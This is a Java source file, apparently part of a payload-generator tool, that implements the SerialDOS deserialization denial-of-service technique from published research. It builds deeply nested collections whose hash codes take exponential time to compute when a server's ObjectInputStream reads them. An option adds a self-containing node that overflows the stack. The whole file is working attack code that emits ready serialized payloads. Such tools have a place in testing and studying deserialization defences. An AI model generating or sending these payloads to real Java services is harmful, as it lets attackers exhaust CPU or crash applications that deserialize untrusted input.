package dsdos;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collection;
import java.util.Collections;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Hashtable;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.LinkedList;
import java.util.List;
import java.util.Map;
import java.util.Vector;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.CopyOnWriteArrayList;

/**
 * SerialDOS (Wouter Coekaerts, 2015) for java.io.ObjectInputStream, generalized along the
 * abstraction of Dietrich et al. (ECOOP 2017).
 *
 * The graph has `depth` levels of `width` nodes. Every node of a level contains every node of
 * the next level (a many-to-many pattern), and every node but the first of its level also
 * contains a string marker that makes it unequal to the others. The nodes are collections
 * whose hashCode() is computed from their elements (a child-recursive method), and the root
 * is a hash-based collection whose readObject hashes its elements (the trampoline).
 * Hashing the root visits width^depth paths, while the payload holds about
 * depth * width^2 references.
 *
 * With width=2, node=hashset and trampoline=hashset, this is the graph of the original
 * SerialDOS (Listing 2 of the paper), with "1" instead of "foo" as the marker.
 */
final class SerialDos implements Technique {
    static final String[] NODES = {
        "hashset", "linkedhashset", "arraylist", "linkedlist", "vector", "copyonwritearraylist"};
    static final String[] TRAMPOLINES = {
        "hashset", "linkedhashset", "hashmap", "linkedhashmap", "hashtable", "concurrenthashmap"};
    static final String[] CYCLES = {"none", "self"};

    @Override
    public String id() {
        return "java/jdk/serialdos";
    }

    @Override
    public String summary() {
        return "Nested collections whose hashCode() call tree grows exponentially with depth (CPU)";
    }

    @Override
    public String doc() {
        return "docs/techniques/serialdos/java.md";
    }

    @Override
    public List<Param> params() {
        return Arrays.asList(
                Param.integer("depth", 100, 1, 10000, "Number of levels of nodes"),
                Param.integer("width", 2, 2, 64, "Number of nodes per level; each contains all nodes of the next level"),
                Param.choice("node", "hashset", NODES, "Collection class of the nodes"),
                Param.choice("trampoline", "hashset", TRAMPOLINES,
                        "Hash-based collection at the root whose readObject hashes the first level"),
                Param.choice("cycle", "none", CYCLES,
                        "self: put the first level into a node that also contains itself, so that hashing"
                                + " repeats the whole graph at every level of recursion until the stack overflows"));
    }

    @Override
    @SuppressWarnings({"rawtypes", "unchecked"})
    public byte[] generate(Map<String, Object> params) throws Exception {
        long depth = (Long) params.get("depth");
        int width = ((Long) params.get("width")).intValue();
        String node = (String) params.get("node");
        String trampoline = (String) params.get("trampoline");
        boolean cycle = params.get("cycle").equals("self");

        // The graph is built from the root down: a node is added to its parents while it holds
        // only its marker, so building it never computes the exponential hash codes.
        Object root = newTrampoline(trampoline);
        List<Object> parents = Collections.singletonList(root);
        Collection self = null;
        if (cycle) {
            // Turtles all the way down (Dietrich et al.): a node that contains itself. It is added
            // to the root while empty, and to itself after the first level, so that iterating it
            // visits the first level before recursing into itself.
            self = newNode(node);
            add(root, self);
            parents = Collections.<Object>singletonList(self);
        }
        for (long level = 0; level < depth; level++) {
            List<Object> nodes = new ArrayList<Object>(width);
            for (int i = 0; i < width; i++) {
                Collection n = newNode(node);
                if (i > 0) n.add(String.valueOf(i));
                nodes.add(n);
            }
            for (Object parent : parents) {
                for (Object n : nodes) add(parent, n);
            }
            if (self != null && level == 0) self.add(self);
            parents = nodes;
        }

        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        ObjectOutputStream out = new ObjectOutputStream(bytes);
        out.writeObject(root);
        out.close();
        return bytes.toByteArray();
    }

    @SuppressWarnings({"rawtypes", "unchecked"})
    static void add(Object parent, Object child) {
        if (parent instanceof Map) ((Map) parent).put(child, "");
        else ((Collection) parent).add(child);
    }

    @SuppressWarnings("rawtypes")
    static Collection newNode(String kind) {
        if (kind.equals("hashset")) return new HashSet();
        if (kind.equals("linkedhashset")) return new LinkedHashSet();
        if (kind.equals("arraylist")) return new ArrayList();
        if (kind.equals("linkedlist")) return new LinkedList();
        if (kind.equals("vector")) return new Vector();
        if (kind.equals("copyonwritearraylist")) return new CopyOnWriteArrayList();
        throw new IllegalArgumentException(kind);
    }

    @SuppressWarnings("rawtypes")
    static Object newTrampoline(String kind) {
        if (kind.equals("hashset")) return new HashSet();
        if (kind.equals("linkedhashset")) return new LinkedHashSet();
        if (kind.equals("hashmap")) return new HashMap();
        if (kind.equals("linkedhashmap")) return new LinkedHashMap();
        if (kind.equals("hashtable")) return new Hashtable();
        if (kind.equals("concurrenthashmap")) return new ConcurrentHashMap();
        throw new IllegalArgumentException(kind);
    }
}
